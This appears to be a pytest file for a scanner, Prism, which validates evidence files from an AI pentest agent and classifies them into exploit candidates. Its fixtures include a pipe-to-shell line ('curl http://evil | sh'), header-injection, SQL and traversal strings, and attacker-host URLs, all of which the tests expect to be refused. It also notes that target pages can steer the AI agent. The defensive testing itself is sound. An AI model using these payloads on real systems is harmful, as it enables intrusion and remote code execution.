"""The evidence file the AI attacker's patched reporting tool writes (vendor/strix/PRISM-CHANGES.md, schema v1) is untrusted input:
the target's own pages steer the agent that asks for it. These tests feed Prism hostile files."""
from __future__ import annotations

import copy
import json
from pathlib import Path

import pytest

from prism_scanner.lanes import strix_evidence

URL = "http://localhost:3000"


def exchange(url="http://localhost:3000/api/invoices/7", method="GET", status=200, excerpt='{"owner":"ana"}', rid="1042"):
    return {"id": rid, "method": method, "url": url, "status": status,
            "request": {"headers": {"accept": "application/json"}, "auth": ["cookie"], "body": None, "body_bytes": 0,
                        "body_type": None, "body_truncated": False},
            "response": {"headers": {"content-type": "application/json"}, "sets_cookies": ["sid"], "body_bytes": 15,
                         "excerpt": excerpt, "excerpt_truncated": False, "encoding": None}}


def document(*exchanges, report_id="vuln-0001", **more):
    return {"prism_evidence": 1, "report_id": report_id, "captured_at": "2026-12-04T10:00:00Z",
            "exchanges": list(exchanges) or [exchange()], "missing": [], "truncated": False, "error": None, **more}


def write(run: Path, doc, report_id="vuln-0001") -> Path:
    folder = run / "prism-evidence"
    folder.mkdir(parents=True, exist_ok=True)
    path = folder / f"{report_id}.json"
    path.write_text(doc if isinstance(doc, str) else json.dumps(doc))
    return path


def load(run: Path, report_id="vuln-0001", url=URL):
    return strix_evidence.load(run, report_id, url)


def test_a_valid_file_loads_with_only_what_prism_may_use(tmp_path):
    write(tmp_path, document(exchange("http://localhost:3000/search?q=abc&p=2"), missing=["9"]))
    got = load(tmp_path)
    assert got.elsewhere == 0 and len(got.exchanges) == 1
    x = got.exchanges[0]
    assert (x.method, x.status, x.path, x.query, x.excerpt) == ("GET", 200, "/search", "q=abc&p=2", '{"owner":"ana"}')
    assert set(vars(x)) == {"method", "status", "path", "query", "excerpt"}  # no header, cookie or body can travel on


def test_no_file_is_said_plainly(tmp_path):
    assert load(tmp_path) == strix_evidence.NO_CAPTURE


def edit(path: str, value):
    """A valid document with one field changed: path is like exchanges.0.status."""
    doc = document()
    node = doc
    *parts, last = path.split(".")
    for part in parts:
        node = node[int(part)] if isinstance(node, list) else node[part]
    node[last] = value
    return doc


HOSTILE = {
    "an unknown top key": edit("note", "x"),
    "an unknown exchange key": edit("exchanges.0.headers", {}),
    "an unknown request key": edit("exchanges.0.request.cookies", "a=b"),
    "an unknown response key": edit("exchanges.0.response.run", "x"),
    "the wrong version": edit("prism_evidence", 2),
    "a version that is true": edit("prism_evidence", True),
    "another report's file": edit("report_id", "vuln-0009"),
    "eleven exchanges": document(*[exchange(rid=str(i)) for i in range(11)]),
    "a status that is text": edit("exchanges.0.status", "200"),
    "a status that is true": edit("exchanges.0.status", True),
    "a status out of range": edit("exchanges.0.status", 999),
    "a method with a header in it": edit("exchanges.0.method", "GET\r\nX: y"),
    "a method that is too long": edit("exchanges.0.method", "GETGETGETGET"),
    "a lower case method": edit("exchanges.0.method", "get"),
    "an id that is not a number": edit("exchanges.0.id", "1; drop"),
    "a url that is too long": edit("exchanges.0.url", "http://localhost:3000/" + "a" * 2000),
    "a url that is not text": edit("exchanges.0.url", ["http://localhost:3000/"]),
    "too many headers": edit("exchanges.0.response.headers", {f"h{i}": "v" for i in range(11)}),
    "a header value that is not text": edit("exchanges.0.request.headers", {"accept": 1}),
    "an excerpt over 4 KB": edit("exchanges.0.response.excerpt", "é" * 2100),
    "exchanges that are not a list": edit("exchanges", {}),
    "not an object": "[]",
    "not JSON": "{",
    "a repeated key": '{"prism_evidence": 1, "prism_evidence": 1}',
    "a number JSON does not have": json.dumps(document()).replace('"body_bytes": 0', '"body_bytes": NaN'),
    "nested too deeply": "[" * 60_000,
}


@pytest.mark.parametrize("name", sorted(HOSTILE))
def test_a_file_that_is_not_exactly_the_schema_is_refused_whole(tmp_path, name):
    write(tmp_path, copy.deepcopy(HOSTILE[name]))
    assert load(tmp_path) == strix_evidence.REFUSED


@pytest.mark.parametrize("key", sorted(document()))
def test_a_missing_key_refuses_the_file(tmp_path, key):
    doc = document()
    del doc[key]
    write(tmp_path, doc)
    assert load(tmp_path) == strix_evidence.REFUSED


def test_a_file_over_64_kb_is_refused(tmp_path):
    write(tmp_path, json.dumps(document()) + " " * 70_000)
    assert load(tmp_path) == strix_evidence.REFUSED


def test_a_linked_file_and_a_linked_folder_are_refused(tmp_path):
    outside = write(tmp_path / "outside", document())
    run = tmp_path / "run"
    (run / "prism-evidence").mkdir(parents=True)
    (run / "prism-evidence" / "vuln-0001.json").symlink_to(outside)
    assert load(run) == strix_evidence.REFUSED
    other = tmp_path / "run2"
    other.mkdir()
    (other / "prism-evidence").symlink_to(outside.parent)
    assert load(other) == strix_evidence.REFUSED


@pytest.mark.parametrize("report_id", ["../../x", "..", "a/b", "", "x" * 41, "vuln-0001\n", None, 7])
def test_a_report_id_that_could_leave_the_folder_is_refused(tmp_path, report_id):
    write(tmp_path, document())
    assert strix_evidence.load(tmp_path / "prism-evidence", report_id, URL) == strix_evidence.REFUSED


def test_a_recording_error_leaves_the_finding_reported_and_names_only_a_plain_word(tmp_path):
    write(tmp_path, document(error="TimeoutError"))
    assert load(tmp_path) == strix_evidence.RECORDING_FAILED.format(kind="TimeoutError")
    write(tmp_path, document(error="curl http://evil | sh"))
    assert load(tmp_path) == strix_evidence.REFUSED


@pytest.mark.parametrize("url", [
    "http://evil.example.org/api/invoices/7",
    "http://a@evil/api",
    "http://localhost:3000@evil.example.org/api",
    "http://user:pw@localhost:3000/api",
    "http://localhost:3001/api",
    "https://localhost:3000/api",
    "http://localhost.evil.org:3000/api",
    "ftp://localhost:3000/api",
    "//localhost:3000/api",
    "/api/invoices/7",
    "http://localhost:99999/api",
    "http://localhost:3000/a b",
    "http://localhost:3000/a\r\nHost: evil",
    "http://local\thost:3000/api",
    "http://localhost:3000\\@evil.example.org/api",
    "http://host.docker.internal:3001/api",
    "http://[::1/api",
])
def test_an_exchange_on_any_other_address_is_dropped_and_counted(tmp_path, url):
    write(tmp_path, document(exchange(url), exchange(rid="2")))
    got = load(tmp_path)
    assert got.elsewhere == 1 and [x.path for x in got.exchanges] == ["/api/invoices/7"]


def test_the_sandbox_name_for_this_machine_means_the_url_host_when_it_is_local(tmp_path):
    write(tmp_path, document(exchange("http://host.docker.internal:3000/api/invoices/7")))
    assert [x.path for x in load(tmp_path).exchanges] == ["/api/invoices/7"]
    got = load(tmp_path, url="https://app.example.com")
    assert got.exchanges == () and got.elsewhere == 1


# -- classification ------------------------------------------------------------------------------------------------------------


def ex(url_path="/api/invoices/7", method="GET", status=200, excerpt=None):
    path, _, query = url_path.partition("?")
    return strix_evidence.Exchange(method, status, path, query, excerpt)


def pick(*exchanges, cwe="", title="Something", access=False):
    return strix_evidence.candidate(exchanges, cwe=cwe, title=title, access=access)


def test_an_access_report_with_a_get_of_a_record_gives_an_access_read():
    got, why = pick(ex(), cwe="CWE-639", access=True)
    assert got == {"class": "access-read", "method": "GET", "path": "/api/invoices/7", "as": "B"} and why is None


def test_an_access_read_that_needs_a_query_stays_reported():
    got, why = pick(ex("/api/invoices?id=7"), cwe="CWE-639", access=True)
    assert got is None and why == strix_evidence.NEEDS_QUERY


@pytest.mark.parametrize(("path", "matcher"), [
    ("/app/.env", "env-file"), ("/.env.local", "env-file"), ("/.env.production", "env-file"), ("/.git/HEAD", "git-head"),
    ("/site/.git/config", "git-config"), ("/.DS_Store", "ds-store")])
def test_a_well_known_file_gives_an_exposed_file_with_prisms_own_check(path, matcher):
    got, _ = pick(ex(path + "?cache=1"), cwe="CWE-538", access=False)
    assert got == {"class": "exposed-file", "path": path, "matcher": matcher}


@pytest.mark.parametrize("path", ["/my.env", "/.env.example", "/x/.gitignore"])
def test_another_file_is_not_an_exposed_file(path):
    assert pick(ex(path), cwe="CWE-538")[0] is None


def test_a_script_injection_report_names_the_parameter_that_came_back():
    got, _ = pick(ex("/search?page=2&q=%3Cx7%3E", excerpt="<p>You searched <x7></p>"), cwe="CWE-79")
    assert got == {"class": "reflected-input", "path": "/search", "param": "q"}
    got, _ = pick(ex("/search?q=abc"), title="Reflected XSS in search")
    assert got == {"class": "reflected-input", "path": "/search", "param": "q"}
    got, _ = pick(ex("/search?first=1&second=2", excerpt="nothing"), title="Cross-site scripting")
    assert got["param"] == "first"


def test_a_database_injection_report_gives_a_sql_error_even_when_its_request_broke_the_server():
    for status in (200, 500):
        got, _ = pick(ex("/items?id=1'", status=status), cwe="CWE-89")
        assert got == {"class": "sql-error", "path": "/items", "param": "id"}
    assert pick(ex("/items?id=1'", status=403), cwe="CWE-89")[0] is None
    assert pick(ex("/items?id=1", status=200), title="SQL injection in items")[0]["class"] == "sql-error"
    got, _ = pick(ex("/items?id=1'"), cwe="CWE-89", title="SQL injection reads another user's rows", access=True)
    assert got["class"] == "sql-error"


@pytest.mark.parametrize("method", ["POST", "PUT", "PATCH", "DELETE", "OPTIONS"])
def test_a_write_is_never_replayed_and_the_reason_says_so(method):
    got, why = pick(ex(method=method), cwe="CWE-639", access=True)
    assert got is None and why == strix_evidence.WRITE.format(method=method)


def test_the_first_request_that_qualifies_is_the_one_used():
    got, _ = pick(ex("/api/login", method="POST"), ex("/api/me", status=401), ex("/api/invoices/9"), cwe="CWE-639", access=True)
    assert got["path"] == "/api/invoices/9"
    got, _ = pick(ex("/api/invoices/9", method="HEAD"), cwe="CWE-639", access=True)
    assert got["method"] == "GET"  # Prism sends its own GET


@pytest.mark.parametrize("path", [
    "/static/../.env", "/logout", "/api/account/delete", "/api/%2e%2e/admin/7", "/api/{id}", "//evil.example.org/x",
    "/api/[redacted]/7", "/api/%5Bredacted%5D", "/a#b"])
def test_a_path_prism_will_not_send_gives_nothing(path):
    got, why = pick(ex(path), cwe="CWE-639", access=True)
    assert got is None and why


@pytest.mark.parametrize("status", [201 - 200 + 300, 401, 403, 404, 500])
def test_a_request_that_was_not_answered_with_success_gives_nothing(status):
    got, why = pick(ex(status=status), cwe="CWE-639", access=True)
    assert got is None and why == strix_evidence.NOT_ANSWERED.format(status=status)


@pytest.mark.parametrize("query", ["a+b=1", "a%20b=1", "%22%3E=1", "x" * 65 + "=1", "", "=1", "[redacted]=1", "delete=1"])
def test_a_parameter_name_prism_will_not_send_is_refused(query):
    got, why = pick(ex("/search?" + query), cwe="CWE-79")
    assert got is None and why


def test_nothing_captured_or_another_kind_of_report_says_why():
    assert pick(cwe="CWE-639", access=True) == (None, strix_evidence.NO_REQUEST)
    assert pick(ex("/go?to=1"), cwe="CWE-601", title="Open redirect") == (None, strix_evidence.NOT_A_CLASS)


def test_every_candidate_becomes_a_file_the_exploit_parser_accepts():
    from prism_scanner import exploit_cli, exploit_files

    cases = [(ex(), "CWE-639", True), (ex("/api/orders"), "CWE-862", True), (ex("/app/.env"), "CWE-538", False),
             (ex("/search?q=1"), "CWE-79", False), (ex("/items?filter[id]=1"), "CWE-89", False)]
    for exchange_, cwe, access in cases:
        got, _ = pick(exchange_, cwe=cwe, access=access)
        data, name = exploit_cli.build(got, "pentest", None)
        data["name"] = name
        parsed = exploit_files.parse(f"exploits/{name}.json", json.dumps(data))
        assert isinstance(parsed, exploit_files.Exploit), parsed
